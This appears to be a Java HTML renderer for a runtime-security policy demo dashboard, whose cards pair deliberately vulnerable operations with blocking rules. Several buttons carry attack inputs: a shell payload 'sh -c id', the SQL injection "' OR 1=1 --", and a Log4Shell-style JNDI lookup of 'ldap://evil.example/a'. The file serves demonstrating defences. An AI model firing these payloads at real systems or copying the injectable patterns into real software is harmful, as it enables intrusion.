package io.byterules.demo.web;

import io.byterules.bootstrap.AgentStatus;
import io.byterules.demo.bundle.BundleDescriptor;
import io.byterules.demo.service.ServiceOutcome;

import java.time.Instant;
import java.time.ZoneOffset;
import java.time.format.DateTimeFormatter;
import java.util.List;

/**
 * Server-side HTML fragment renderer for the ByteRules demo dashboard.
 */
public final class HtmlRenderer {

    private static final DateTimeFormatter TS_FORMAT =
            DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss 'UTC'").withZone(ZoneOffset.UTC);

    /** Renders the full demo dashboard HTML page. */
    public String renderDashboard(
            AgentStatus status,
            boolean testModeEnabled,
            List<BundleDescriptor> bundles,
            List<String> auditEntries,
            String statusFeedback) {
        StringBuilder sb = new StringBuilder();
        sb.append("<!DOCTYPE html>\n")
                .append("<html lang='en'>\n")
                .append("<head>\n")
                .append("  <meta charset='UTF-8'>\n")
                .append("  <meta name='viewport' content='width=device-width, initial-scale=1.0'>\n")
                .append("  <title>ByteRules Interactive Demo</title>\n")
                .append("  <script src='/static/htmx.min.js'></script>\n")
                .append("  <link rel='stylesheet' href='/static/demo.css'>\n")
                .append("</head>\n")
                .append("<body>\n")
                .append("<header class='topbar'>\n")
                .append("  <div class='container topbar-inner'>\n")
                .append("    <div>\n")
                .append("      <h1>ByteRules Interactive Demo</h1>\n")
                .append("      <p class='subtitle'>Runtime Security, Policy Enforcement, Exit Injection &amp; Hot-Reload Playground</p>\n")
                .append("    </div>\n")
                .append("    <div class='topbar-links'>\n")
                .append("      <span class='pill'>Java 8+</span>\n")
                .append("      <span class='pill'>HTMX 2</span>\n")
                .append("    </div>\n")
                .append("  </div>\n")
                .append("</header>\n")
                .append("<main class='container'>\n");

        sb.append(renderStatusPanel(status, testModeEnabled, bundles, statusFeedback));

        sb.append("  <section class='section-grid'>\n")
                .append("    <div class='playground-col'>\n")
                .append("      <h2 class='section-title'>Interactive Vulnerability &amp; Policy Playground</h2>\n")
                .append("      <div class='cards-grid'>\n")
                .append(renderCommandCard())
                .append(renderSqlCard())
                .append(renderJndiCard())
                .append(renderTransferCard())
                .append(renderCustomerCard())
                .append(renderTestRuleCard())
                .append("      </div>\n")
                .append("    </div>\n")
                .append("    <div class='audit-col'>\n")
                .append(renderAuditPanel(auditEntries))
                .append("    </div>\n")
                .append("  </section>\n")
                .append("</main>\n")
                .append("</body>\n")
                .append("</html>\n");
        return sb.toString();
    }

    /** Renders the agent status, metrics, and bundle toggle panel fragment. */
    public String renderStatusPanel(
            AgentStatus status,
            boolean testModeEnabled,
            List<BundleDescriptor> bundles,
            String feedback) {
        StringBuilder sb = new StringBuilder();
        sb.append("<section id='status-panel' class='panel status-panel'>\n");
        sb.append("  <div class='panel-header'>\n");
        sb.append("    <div class='status-badges'>\n");
        sb.append("      <h2>Agent &amp; Bundle Status</h2>\n");
        if (status.isActive()) {
            sb.append("      <span class='badge badge-ok'>AGENT ACTIVE</span>\n");
        } else {
            sb.append("      <span class='badge badge-warn'>AGENT INACTIVE (UNPROTECTED)</span>\n");
        }
        if (testModeEnabled) {
            sb.append("      <span class='badge badge-info'>TEST MODE: ON</span>\n");
        } else {
            sb.append("      <span class='badge badge-muted'>TEST MODE: OFF</span>\n");
        }
        sb.append("    </div>\n");
        sb.append("    <div class='header-actions'>\n");
        sb.append("      <button type='button' class='btn btn-secondary' ")
                .append("hx-get='/partials/status' hx-target='#status-panel' hx-swap='outerHTML'>Refresh</button>\n");
        sb.append("    </div>\n");
        sb.append("  </div>\n");

        sb.append("  <div class='metrics-row'>\n");
        sb.append(metricBox("Active Bundles", Integer.toString(status.getActiveBundleCount())));
        sb.append(metricBox("Active Rules", Integer.toString(status.getActiveRuleCount())));
        sb.append(metricBox("Retransformations", Long.toString(status.getRetransformationCount())));
        String lastReload;
        if (status.getLastReloadEpochMillis() > 0L) {
            lastReload = TS_FORMAT.format(Instant.ofEpochMilli(status.getLastReloadEpochMillis()));
        } else {
            lastReload = "Never";
        }
        sb.append(metricBox("Last Reload", lastReload));
        sb.append(metricBox("Evaluations", Long.toString(status.getEvaluatedCount())));
        sb.append(metricBox("Audits", Long.toString(status.getAuditCount())));
        sb.append(metricBox("Blocked", Long.toString(status.getBlockedCount())));
        sb.append(metricBox("Injected", Long.toString(status.getInjectedCount())));
        sb.append(metricBox("Rule Errors", Long.toString(status.getRuleErrorCount())));
        sb.append("  </div>\n");

        if (!status.isLastReloadSuccess() && status.getLastReloadError() != null) {
            sb.append("  <div class='alert alert-error'>Last reload error: ")
                    .append(escapeHtml(status.getLastReloadError()))
                    .append("</div>\n");
        }
        if (feedback != null && !feedback.trim().isEmpty()) {
            sb.append("  <div class='alert alert-info'>")
                    .append(escapeHtml(feedback))
                    .append("</div>\n");
        }

        sb.append("  <div class='bundle-list'>\n");
        if (bundles == null || bundles.isEmpty()) {
            sb.append("    <p class='muted'>No bundles discovered.</p>\n");
        } else {
            for (BundleDescriptor bundle : bundles) {
                sb.append("    <div class='bundle-card'>\n");
                sb.append("      <div class='bundle-meta'>\n");
                sb.append("        <div class='bundle-title-row'>\n");
                sb.append("          <strong>").append(escapeHtml(bundle.getName())).append("</strong>\n");
                sb.append("          <span class='code-tag'>").append(escapeHtml(bundle.getDirectoryName())).append("</span>\n");
                if (bundle.isEnabled()) {
                    sb.append("          <span class='badge badge-ok'>ENABLED</span>\n");
                } else {
                    sb.append("          <span class='badge badge-muted'>DISABLED</span>\n");
                }
                if ("TEST".equalsIgnoreCase(bundle.getDefaultMode())) {
                    sb.append("          <span class='badge badge-info'>TEST</span>\n");
                }
                sb.append("        </div>\n");
                sb.append("        <p class='bundle-desc'>").append(escapeHtml(bundle.getDescription())).append("</p>\n");
                sb.append("        <p class='bundle-sub'>ID: <code>").append(escapeHtml(bundle.getId()))
                        .append("</code> &middot; v").append(escapeHtml(bundle.getVersion()))
                        .append(" &middot; ").append(bundle.getRuleCount()).append(" rule(s)</p>\n");
                sb.append("      </div>\n");
                sb.append("      <div class='bundle-actions'>\n");
                String buttonLabel;
                String buttonClass;
                if (bundle.isEnabled()) {
                    buttonLabel = "Disable";
                    buttonClass = "btn btn-danger-outline";
                } else {
                    buttonLabel = "Enable";
                    buttonClass = "btn btn-success-outline";
                }
                sb.append("        <button type='button' class='").append(buttonClass).append("' ")
                        .append("hx-post='/api/bundles/toggle' ")
                        .append("hx-vals='{\"bundle\":\"").append(escapeHtml(bundle.getDirectoryName())).append("\"}' ")
                        .append("hx-target='#status-panel' hx-swap='outerHTML'>")
                        .append(buttonLabel)
                        .append("</button>\n");
                sb.append("      </div>\n");
                sb.append("    </div>\n");
            }
        }
        sb.append("  </div>\n");
        sb.append("</section>\n");
        return sb.toString();
    }

    /** Renders the recent audit log panel fragment. */
    public String renderAuditPanel(List<String> auditEntries) {
        StringBuilder sb = new StringBuilder();
        sb.append("<section id='audit-panel' class='panel audit-panel' ")
                .append("hx-get='/partials/audit' hx-trigger='every 2s' hx-swap='outerHTML'>\n");
        sb.append("  <div class='panel-header'>\n");
        sb.append("    <h2>Live Audit Feed</h2>\n");
        sb.append("    <button type='button' class='btn btn-secondary' ")
                .append("hx-post='/api/audit/clear' hx-target='#audit-panel' hx-swap='outerHTML'>Clear</button>\n");
        sb.append("  </div>\n");
        sb.append("  <p class='muted small'>Polled every 2s via HTMX from <code>RuleDispatcher.setAuditSink(...)</code></p>\n");
        sb.append("  <div class='audit-feed'>\n");
        if (auditEntries == null || auditEntries.isEmpty()) {
            sb.append("    <div class='audit-empty'>No audit events recorded yet. Trigger a scenario on the left.</div>\n");
        } else {
            for (String entry : auditEntries) {
                sb.append("    <div class='audit-entry'>").append(escapeHtml(entry)).append("</div>\n");
            }
        }
        sb.append("  </div>\n");
        sb.append("</section>\n");
        return sb.toString();
    }

    /** Renders a {@link ServiceOutcome} result card fragment. */
    public String renderOutcome(ServiceOutcome outcome) {
        String badgeClass;
        if (outcome.getStatus() == ServiceOutcome.Status.BLOCKED) {
            badgeClass = "badge badge-blocked";
        } else if (outcome.getStatus() == ServiceOutcome.Status.FAULT) {
            badgeClass = "badge badge-fault";
        } else if (outcome.getStatus() == ServiceOutcome.Status.ERROR) {
            badgeClass = "badge badge-error";
        } else {
            badgeClass = "badge badge-allowed";
        }

        StringBuilder sb = new StringBuilder();
        sb.append("<div class='outcome-box'>\n");
        sb.append("  <div class='outcome-head'>\n");
        sb.append("    <span class='").append(badgeClass).append("'>")
                .append(escapeHtml(outcome.getStatus().name())).append("</span>\n");
        sb.append("    <strong>").append(escapeHtml(outcome.getTitle())).append("</strong>\n");
        sb.append("  </div>\n");
        if (!outcome.getDetail().isEmpty()) {
            sb.append("  <p class='outcome-detail'>").append(escapeHtml(outcome.getDetail())).append("</p>\n");
        }
        if (!outcome.getOutput().isEmpty()) {
            sb.append("  <pre class='outcome-pre'>").append(escapeHtml(outcome.getOutput())).append("</pre>\n");
        }
        sb.append("</div>\n");
        return sb.toString();
    }

    private static String renderCommandCard() {
        return "<article class='card'>\n"
                + "  <h3>1. Command Execution (RCE)</h3>\n"
                + "  <p class='card-sub'>Calls <code>ProcessBuilder.start()</code>. Rule <code>block-shell-exec</code> blocks <code>sh</code>/<code>bash</code>/<code>cmd</code>/<code>powershell</code>.</p>\n"
                + "  <form hx-post='/api/command' hx-target='#command-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Command</label>\n"
                + "    <input type='text' name='command' value='echo hello' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Run Command</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/command' hx-vals='{\"command\":\"echo hello\"}' hx-target='#command-result' hx-swap='innerHTML'>Safe: echo hello</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/command' hx-vals='{\"command\":\"sh -c id\"}' hx-target='#command-result' hx-swap='innerHTML'>Attack: sh -c id</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='command-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderSqlCard() {
        return "<article class='card'>\n"
                + "  <h3>2. SQL Injection (H2)</h3>\n"
                + "  <p class='card-sub'>Executes concatenated SQL via <code>Statement.executeQuery()</code>. Rule <code>audit-suspicious-sql</code> audits injection patterns.</p>\n"
                + "  <form hx-post='/api/sql' hx-target='#sql-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Username Lookup</label>\n"
                + "    <input type='text' name='username' value='alice' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Run Query</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/sql' hx-vals='{\"username\":\"alice\"}' hx-target='#sql-result' hx-swap='innerHTML'>Safe: alice</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/sql' hx-vals='{\"username\":\"&#39; OR 1=1 --\"}' hx-target='#sql-result' hx-swap='innerHTML'>Attack: &apos; OR 1=1 --</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='sql-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderJndiCard() {
        return "<article class='card'>\n"
                + "  <h3>3. JNDI Lookup (Log4Shell-style)</h3>\n"
                + "  <p class='card-sub'>Calls <code>InitialContext.lookup()</code>. Rule <code>block-remote-jndi</code> blocks <code>ldap://</code>, <code>ldaps://</code>, and <code>rmi://</code>.</p>\n"
                + "  <form hx-post='/api/jndi' hx-target='#jndi-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>JNDI Name / URL</label>\n"
                + "    <input type='text' name='name' value='java:comp/env/demo' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Lookup</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/jndi' hx-vals='{\"name\":\"java:comp/env/demo\"}' hx-target='#jndi-result' hx-swap='innerHTML'>Safe: java:comp/env/demo</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/jndi' hx-vals='{\"name\":\"ldap://evil.example/a\"}' hx-target='#jndi-result' hx-swap='innerHTML'>Attack: ldap://evil.example/a</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='jndi-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderTransferCard() {
        return "<article class='card'>\n"
                + "  <h3>4. Payment Transfer (RuleContext)</h3>\n"
                + "  <p class='card-sub'>Opens <code>RuleContext</code> with user &amp; role. Rule <code>block-unapproved-transfer</code> blocks &gt; $1000 unless <code>role == ADMIN</code>.</p>\n"
                + "  <form hx-post='/api/transfer' hx-target='#transfer-result' hx-swap='innerHTML'>\n"
                + "    <div class='two-col'>\n"
                + "      <div>\n"
                + "        <label class='field-label'>User / Role</label>\n"
                + "        <select name='principal' class='input'>\n"
                + "          <option value='alice:USER'>alice (USER)</option>\n"
                + "          <option value='bob:ADMIN'>bob (ADMIN)</option>\n"
                + "        </select>\n"
                + "      </div>\n"
                + "      <div>\n"
                + "        <label class='field-label'>Amount ($)</label>\n"
                + "        <input type='number' step='0.01' name='amount' value='2500' class='input'>\n"
                + "      </div>\n"
                + "    </div>\n"
                + "    <label class='field-label'>Recipient</label>\n"
                + "    <input type='text' name='recipient' value='acme-corp' class='input'>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Submit Transfer</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/transfer' hx-vals='{\"principal\":\"alice:USER\",\"amount\":\"500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$500 (USER)</button>\n"
                + "      <button type='button' class='btn btn-danger-outline' hx-post='/api/transfer' hx-vals='{\"principal\":\"alice:USER\",\"amount\":\"2500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$2500 (USER)</button>\n"
                + "      <button type='button' class='btn btn-secondary' hx-post='/api/transfer' hx-vals='{\"principal\":\"bob:ADMIN\",\"amount\":\"2500\",\"recipient\":\"acme-corp\"}' hx-target='#transfer-result' hx-swap='innerHTML'>$2500 (ADMIN)</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='transfer-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderCustomerCard() {
        return "<article class='card'>\n"
                + "  <h3>5. Customer Profile (EXIT PII Redaction)</h3>\n"
                + "  <p class='card-sub'>Calls <code>CustomerService.getCustomerProfile()</code>. Rule <code>redact-pii-on-exit</code> masks SSN via <code>ctx.setReturnValue()</code>.</p>\n"
                + "  <form hx-post='/api/customer' hx-target='#customer-result' hx-swap='innerHTML'>\n"
                + "    <label class='field-label'>Customer ID</label>\n"
                + "    <select name='customerId' class='input'>\n"
                + "      <option value='cust-1001'>cust-1001 (Alice Mercer)</option>\n"
                + "      <option value='cust-1002'>cust-1002 (Bob Vance)</option>\n"
                + "    </select>\n"
                + "    <div class='btn-row'>\n"
                + "      <button type='submit' class='btn btn-primary'>Fetch Profile</button>\n"
                + "    </div>\n"
                + "  </form>\n"
                + "  <div id='customer-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String renderTestRuleCard() {
        return "<article class='card'>\n"
                + "  <h3>6. Test Rule: Fault Injection (TEST Mode)</h3>\n"
                + "  <p class='card-sub'>Calls <code>PaymentService.checkGatewayHealth()</code>. Rule <code>inject-service-timeout</code> is dormant unless <code>-Dbyterules.test.enabled=true</code>.</p>\n"
                + "  <div class='btn-row'>\n"
                + "    <button type='button' class='btn btn-primary' hx-post='/api/test-rule' hx-target='#test-rule-result' hx-swap='innerHTML'>Check Gateway Health</button>\n"
                + "  </div>\n"
                + "  <div id='test-rule-result' class='result-slot'></div>\n"
                + "</article>\n";
    }

    private static String metricBox(String label, String value) {
        return "<div class='metric-box'><span class='metric-label'>"
                + escapeHtml(label)
                + "</span><strong class='metric-value'>"
                + escapeHtml(value)
                + "</strong></div>\n";
    }

    /** Escapes HTML special characters ({@code &}, {@code <}, {@code >}, quotes) in {@code text}. */
    public static String escapeHtml(String text) {
        if (text == null) {
            return "";
        }
        StringBuilder out = new StringBuilder(text.length());
        for (int i = 0; i < text.length(); i++) {
            char ch = text.charAt(i);
            if (ch == '&') {
                out.append("&amp;");
            } else if (ch == '<') {
                out.append("&lt;");
            } else if (ch == '>') {
                out.append("&gt;");
            } else if (ch == '"') {
                out.append("&quot;");
            } else if (ch == '\'') {
                out.append("&#39;");
            } else {
                out.append(ch);
            }
        }
        return out.toString();
    }

}
